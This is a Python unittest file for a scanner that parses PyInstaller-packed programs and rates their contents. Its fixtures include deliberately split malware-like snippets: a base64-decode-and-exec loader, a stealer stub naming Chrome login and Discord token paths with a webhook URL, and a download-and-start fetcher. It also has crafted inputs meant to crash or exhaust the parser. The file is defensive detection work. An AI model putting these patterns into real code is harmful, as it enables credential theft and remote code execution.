# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Programs packed with PyInstaller: reading them, rating what is inside, and made-up files that must not hurt the reader.

The packages are built here in memory. Their code is only compiled, never run, and nothing in them does any harm: words
that a scanner looks for are split up in this file."""
import base64
import hashlib
import marshal
import os
import random
import struct
import sys
import time
import unittest
import zlib
from unittest import mock

from tests import _env
import engine as E
import pypack as K
from tests.test_aegis import tiny_pe

VERSION = sys.version_info[0] * 100 + sys.version_info[1]
AEGIS = 'Aegis model: its structure looks much like malware'


def word(s):
    return s.replace('~~', '')


def code(text, name='a.py'):
    return marshal.dumps(compile(word(text), name, 'exec', dont_inherit=True))


def modules(mods, version=VERSION):
    """A PYZ archive. mods: {name: compiled code, or None for a folder of modules without code}"""
    body, rows = b'', []
    for name, raw in mods.items():
        z = b'' if raw is None else zlib.compress(raw)
        if raw is None:
            z = zlib.compress(b'')
        rows.append((name, (0, 17 + len(body), len(z))))
        body += z
    return b'PYZ\0' + b'\0' * 4 + struct.pack('>I', 17 + len(body)) + b'\0' * 5 + body + marshal.dumps(rows)


def package(entries, version=VERSION, between=b'', cookie=True):
    """entries: [(type, name, data, packed or not)]"""
    body, toc = b'', b''
    for kind, name, data, packed in entries:
        z = zlib.compress(data) if packed else data
        n = name.encode() + b'\0'
        n += b'\0' * (-(18 + len(n)) % 16)
        toc += struct.pack('>4IBc', 18 + len(n), len(body), len(z), len(data), packed, kind.encode()) + n
        body += z
    body += between
    out = body + toc
    if cookie:
        out += K.COOKIE + struct.pack('>4I', len(out) + K.COOKIE_SIZE, len(body), len(toc), version) + b'python313.dll'.ljust(64, b'\0')
    return out


def program(main='print("hello")', mods=None, files=(), **kw):
    """A small program (its machine code is a single 'ret') with a package behind it."""
    entries = [('m', 'struct', code('import _struct'), 1), ('s', 'main', code(main), 1)]
    entries += [('z', 'PYZ.pyz', modules(mods if mods is not None else {'helper': code('def f(a):\n    return a + 1')}), 0)]
    entries += [(k, n, d, 1) for k, n, d in files]
    return tiny_pe() + package(entries, **kw)


def rate(data, name='tool.exe', known=True, aegis=True):
    """The rating of a program. known: its starter counts as PyInstaller's own. aegis: Aegis takes the starter for malware."""
    ids = {K.starter_id(tiny_pe()): 'test'} if known else {}

    def score(r, data, size, path=None):
        if aegis and K.COOKIE in bytes(data):
            E.add(r, 20, AEGIS)
            r['details']['Aegis'] = '99.9% similar to malware'

    r = E.new_result(name, len(data))
    with mock.patch.object(K, 'STARTERS', ids), mock.patch.object(E, 'aegis_check', score):
        E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r


def said(r):
    return ' | '.join(t for _, t, _ in r['reasons'])


HIDDEN = 'import ba~~se64, zlib\nex~~ec(zlib.decom~~press(ba~~se64.b64de~~code("%s")))\n' % base64.b64encode(
    random.Random(1).randbytes(900)).decode()
STEALER = ('import sqlite3\nA = "\\\\Goo~~gle\\\\Chrome\\\\User Da~~ta\\\\Default\\\\Login Da~~ta"\nB = "\\\\Disc~~ord\\\\Local Stor~~age\\\\lev~~eldb"\n'
           'C = "https://disc~~ord.com/api/web~~hooks/1/x"\n')
FETCHER = ('import os, urllib.request\ndef go():\n    urllib.request.urlre~~trieve("https://example.com/a.ex~~e", "a")\n    os.start~~file("a")\n')


class Reading(unittest.TestCase):
    def test_names_and_texts_of_code_are_read_and_nothing_is_run(self):
        src = 'class A:\n    def f(self, x=("deep", b"bytes", 1.5, 2**80, 1j, None, True, ...)):\n        return os.getcwd() + "inner"\nraise SystemExit("ran")\n'
        c = K.read_code(marshal.dumps(compile(src, 'x', 'exec')), VERSION)
        names = {n for p, _ in c.parts() for n in p.names}
        texts = {v for _, found in c.parts() for v in found}
        self.assertLessEqual({'SystemExit', 'os', 'getcwd'}, names)
        self.assertLessEqual({'ran', 'deep', b'bytes', 'inner'}, texts)

    def test_every_module_of_this_python_can_be_read(self):
        """The names and texts must be those that Python itself finds in it."""
        def own(c, names, texts):
            names.update(c.co_names)
            todo = list(c.co_consts)
            while todo:
                x = todo.pop()
                if hasattr(x, 'co_code'):
                    own(x, names, texts)
                elif isinstance(x, (str, bytes)):
                    texts.add(x)
                elif isinstance(x, (tuple, frozenset)):
                    todo += x
                elif isinstance(x, slice):
                    todo += [x.start, x.stop, x.step]
        folder, n = os.path.dirname(os.__file__), 0
        for f in sorted(os.listdir(folder)):
            if f.endswith('.py') and n < 60:
                with open(os.path.join(folder, f), 'rb') as h:
                    c = compile(h.read(), f, 'exec', dont_inherit=True)
                names, texts = set(), set()
                own(c, names, texts)
                got = K.read_code(marshal.dumps(c), VERSION)
                self.assertEqual({x for p, _ in got.parts() for x in p.names}, names, f)
                self.assertEqual({x for _, found in got.parts() for x in found}, texts, f)
                n += 1
        self.assertGreater(n, 40)

    def test_code_of_older_versions_of_python(self):
        """Python 3.6 to 3.10 write a function in another order. None of these is here to ask, so it is written by hand."""
        def number(n):
            return struct.pack('<i', n)

        def text(s):
            return b'z' + bytes([len(s)]) + s.encode()

        def many(*x):
            return b')' + bytes([len(x)]) + b''.join(x)

        def function(version, name, names, consts, local=()):
            out = b'c' + number(0) + (number(0) if version >= 308 else b'') + number(0) + number(len(local)) + number(2) + number(64)
            out += b's' + number(2) + b'd\0' + many(*consts) + many(*map(text, names)) + many(*map(text, local)) + many() + many()
            return out + text('a.py') + text(name) + number(1) + b's' + number(2) + b'\1\1'

        for version in (306, 307, 308, 309, 310):
            inner = function(version, 'go', ['getcwd'], [b'N', text('inside')], ['x', 'y'])
            raw = function(version, '<module>', ['os', 'go'], [b'i' + number(7), inner, text('go'), many(text('deep'), b'T')])
            head = b'\x42\x0d\r\n' + bytes(8 if version < 307 else 12)
            for what, data in (('as it is', raw), ('with the header of a .pyc file', head + raw)):
                got = K.read_code(data, version).parts()
                self.assertEqual([c.names for c, _ in got], [('os', 'go'), ('getcwd',)], (version, what))
                self.assertEqual([t for _, t in got], [['go', 'deep'], ['inside']], (version, what))
                self.assertEqual(got[1][0].local, ('x', 'y'))

    def test_the_files_of_a_package(self):
        d = program(files=[('x', 'data\\a.txt', b'text')])
        k = K.find_package(d, 0, len(d))
        self.assertEqual([(e[0], e[1]) for e in k.entries], [('m', 'struct'), ('s', 'main'), ('z', 'PYZ.pyz'), ('x', 'data\\a.txt')])
        self.assertEqual(k.version, VERSION)
        self.assertEqual(K.content(d, k.entries[3], 100), (b'text', True))
        self.assertEqual(K.content(d, k.entries[3], 2)[0], b'te')
        self.assertFalse(K.content(d, k.entries[3], 2)[1])
        self.assertIsNone(K.find_package(b'MZ' + bytes(5000), 0, 5002))


class MadeUp(unittest.TestCase):
    """Files made to crash the reader, to keep it busy or to fill the memory."""

    def bad(self, raw, seconds=5):
        t = time.time()
        with self.assertRaises(K.Bad):
            K.read_code(raw, VERSION)
        self.assertLess(time.time() - t, seconds)

    def test_nesting_lengths_and_references(self):
        self.bad(b')\x01' * 100_000)
        self.bad(b'(\xff\xff\xff\x7f')
        self.bad(b'(\xff\xff\xff\xff')
        self.bad(b's\xff\xff\xff\x7f')
        self.bad(b'r\x05\0\0\0')
        self.bad(b'\xa9\x01r\0\0\0\0')              # a list that holds itself
        self.bad(b'c' * 5000)
        self.bad(b'')
        self.bad(b'{' + b'N' * 100)
        self.bad(b'l\xff\xff\xff\x7f')

    def test_one_text_used_over_and_over(self):
        # 20 levels of a list with ten times the one before it: 10**20 texts, if they were all looked at
        x = ('some text',)
        for _ in range(20):
            x = (x,) * 10
        t = time.time()
        self.assertIn('some text', K.as_text(K.Code((), x, ()).parts()))
        # the same list in thousands of functions, and a long text in all of them
        many = K.Code((), tuple(K.Code(('f',), x, ()) for _ in range(20_000)), ())
        self.assertEqual(len(many.parts()), 20_001)
        with self.assertRaises(K.Bad):
            K.Code((), tuple(K.Code((), ('y' * 1_000_000,), ()) for _ in range(500)), ()).parts()
        self.assertLess(time.time() - t, 5)

    def test_random_damage_only_ever_gives_bad(self):
        good, rnd = code(STEALER + FETCHER), random.Random(7)
        whole = program(STEALER)
        for n in range(1500):
            b = bytearray(good)
            for _ in range(rnd.randint(1, 6)):
                b[rnd.randrange(len(b))] = rnd.randrange(256)
            try:
                K.as_text(K.read_code(bytes(b[:rnd.randint(1, len(b))] if n % 3 == 0 else b), VERSION).parts())
            except K.Bad:
                pass
        at = whole.rfind(K.COOKIE)
        for n in range(300):
            b = bytearray(whole)
            for _ in range(rnd.randint(1, 4)):
                b[rnd.randrange(at - 250, len(b))] = rnd.randrange(256)
            r = rate(bytes(b))
            self.assertFalse(r['error'], n)

    def test_a_package_that_unpacks_to_a_lot_is_cut_off(self):
        big = zlib.compress(bytes(200 << 20), 9)
        t = time.time()
        out, whole = K.unpack(big, 1 << 20)
        self.assertEqual((len(out), whole), (1 << 20, False))
        self.assertLess(time.time() - t, 3)

    def test_a_list_of_files_that_points_outside_or_never_ends(self):
        d = bytearray(package([('s', 'main', code('1'), 1)]))
        at = d.rfind(K.COOKIE)
        toc, size = struct.unpack_from('>2I', d, at + 12)
        for k, v in ((0, 0), (0, 5), (4, 1 << 31), (8, 1 << 31)):
            b = bytearray(d)
            struct.pack_into('>I', b, toc + k, v)
            with self.assertRaises(K.Bad):
                K.find_package(bytes(b), 0, len(b))
        # a second mark behind the package is not enough to hide it
        k = K.find_package(bytes(d) + K.COOKIE + bytes(100), 0, len(d) + 108)
        self.assertEqual(k.entries[0][1], 'main')


class Rating(unittest.TestCase):
    def test_an_ordinary_program_is_low_and_its_starter_does_not_count(self):
        r = rate(program())
        self.assertLess(r['score'], 12, r['reasons'])
        self.assertFalse(r['incomplete'], r['details'])
        self.assertNotIn(AEGIS, said(r))
        self.assertIn('not counted', r['details']['Aegis'])

    def test_the_starter_counts_when_it_is_not_known_or_was_changed(self):
        self.assertIn(AEGIS, said(rate(program(), known=False)))
        d = bytearray(program())
        code_at = struct.unpack_from('<I', d, 0x80 + 24 + struct.unpack_from('<H', d, 0x80 + 20)[0] + 20)[0]
        d[code_at + 40] ^= 0x90                                 # one byte of its machine code
        self.assertIn(AEGIS, said(rate(bytes(d))))
        d = bytearray(program())
        struct.pack_into('<I', d, 0x80 + 24 + 16, 0x1010)       # another place to start at
        self.assertIn(AEGIS, said(rate(bytes(d))))

    def test_the_starter_counts_when_not_everything_was_read(self):
        locked = {'helper': b'\x00' * 200}
        extra = random.Random(3).randbytes(5000)
        for what, d in (('a module that is no code', program(mods=locked)),
                        ('data between the files', program(between=extra)),
                        ('data behind the package', program() + extra),
                        ('PyArmor', program(mods={'pyarmor_runtime_000000.x': code('1')}))):
            r = rate(d)
            self.assertIn(AEGIS, said(r), what)
            self.assertGreaterEqual(r['score'], 20, what)
        for d in (program(mods=locked), program(between=extra), program(mods={'pyarmor_runtime_000000.x': code('1')})):
            self.assertTrue(rate(d)['incomplete'])

    def test_harm_in_the_code_is_found(self):
        for name, src, words in (('hidden', HIDDEN, 'unpacks hidden code and runs it'),
                                 ('fetch', FETCHER, 'downloads a program and starts it'),
                                 ('steal', STEALER, 'reads browser passwords')):
            for where, d in (('main', program(src)), ('module', program(mods={'json.tool': code(src), 'b': code('2')}))):
                r = rate(d)
                self.assertGreaterEqual(r['score'], 20, (name, where, r['reasons']))
                self.assertIn(words, ' '.join(w for m in r['members'] for w in m['why']), (name, where))
        r = rate(program(STEALER))
        self.assertGreaterEqual(r['score'], 45, r['reasons'])

    def test_a_suspicious_part_is_not_made_high_by_the_starter(self):
        r = rate(program(HIDDEN))
        self.assertEqual(r['level'], 'medium', r['reasons'])

    def test_a_program_inside_is_checked_like_any_other(self):
        r = rate(program(files=[('x', 'pictures\\cat.jpg', tiny_pe())]))
        self.assertGreaterEqual(r['score'], 20, r['reasons'])
        self.assertIn('cat.jpg', said(r))

    def test_ordinary_code_that_only_looks_a_bit_alike(self):
        blob = base64.b64encode(random.Random(5).randbytes(3000)).decode()
        for src in ('import base64\nICON = "%s"\ndef icon():\n    return base64.b64decode(ICON)\n' % blob,        # a picture in the code
                    'import json, urllib.request\ndef f(u):\n    return json.loads(urllib.request.urlopen(u).read())\n',
                    'import subprocess\nHELP = "https://example.com/docs/setup.html"\nsubprocess.run(["git", "status"])\n',
                    'import marshal, zlib\ndef f(d):\n    return marshal.loads(zlib.decompress(d))\n'):
            r = rate(program(src))
            self.assertLess(r['score'], 12, (src[:60], r['reasons'], r.get('members')))

    def test_no_time_left_is_said(self):
        r = E.new_result('tool.exe')
        ctx = E.new_ctx(seconds=-1)
        subs, ranges = E.python_package(r, program(), len(tiny_pe()), len(program()), ctx, 0)
        self.assertTrue(r['incomplete'])
        self.assertFalse(r['python_read'])

    def test_old_setups_of_ellis_are_known_by_their_fingerprint_only(self):
        d = program(STEALER)
        with mock.patch.object(E, 'OWN_OLD_SETUPS', {len(d): hashlib.sha256(d).hexdigest()}):
            self.assertLess(rate(d)['score'], 12)
            other = bytearray(d)
            other[2000] ^= 1
            self.assertGreaterEqual(rate(bytes(other), known=False)['score'], 45)
        self.assertEqual({len(v) for v in E.OWN_OLD_SETUPS.values()}, {64})

    def test_the_starters_on_the_list_are_whole_fingerprints(self):
        self.assertGreater(len(K.STARTERS), 200)
        self.assertTrue(all(len(k) == 64 and set(k) <= set('0123456789abcdef') for k in K.STARTERS))
        for v in ('3.6, 32-bit', '4.10, 64-bit', '5.13.2, 64-bit', '6.0.0, 64-bit', '6.22.3, 64-bit ARM', '6.22.3, 64-bit'):
            self.assertTrue(any(x.startswith(v + ', with') or x.split(' to ')[-1].startswith(v + ', with') for x in K.STARTERS.values()), v)
        self.assertEqual(K.starter_id(b'MZ'), '')
        self.assertEqual(K.starter_id(bytes(2000)), '')

    def test_time_stamps_and_the_icon_do_not_change_a_starter(self):
        a, b = bytearray(tiny_pe()), bytearray(tiny_pe())
        struct.pack_into('<I', b, 0x80 + 8, 0x12345678)
        self.assertEqual(K.starter_id(bytes(a)), K.starter_id(bytes(b)))


class ManySmallFiles(unittest.TestCase):
    def zipped(self, names):
        import io
        import zipfile
        f = io.BytesIO()
        with zipfile.ZipFile(f, 'w') as z:
            for n in names:
                z.writestr(n, 'x' * 40)
        r = E.new_result('a.zip')
        E.analyze_blob(r, 'a.zip', f.getvalue(), E.new_ctx(), 0)
        E.finalize(r)
        return r

    def test_small_harmless_files_do_not_use_up_the_limit(self):
        self.assertFalse(self.zipped([f'zones/{n}' for n in range(900)])['incomplete'])
        self.assertFalse(self.zipped([f'zones/{n}' for n in range(2100)])['incomplete'])
        self.assertFalse(self.zipped([f'a/{n}.bat' for n in range(450)])['incomplete'])      # (more than 400 while they are small)
        with mock.patch.object(E._Room, 'take', lambda room, size, name='': False):
            self.assertFalse(self.zipped([f'a/{n}.bat' for n in range(450)])['incomplete'])  # (1,000 of Windows' own kinds beyond that)
            self.assertTrue(self.zipped([f'a/{n}.bat' for n in range(1010)])['incomplete'])
            self.assertTrue(self.zipped([f'a/{n}.js' for n in range(450)])['incomplete'])    # of the others, those that start something


if __name__ == '__main__':
    unittest.main()
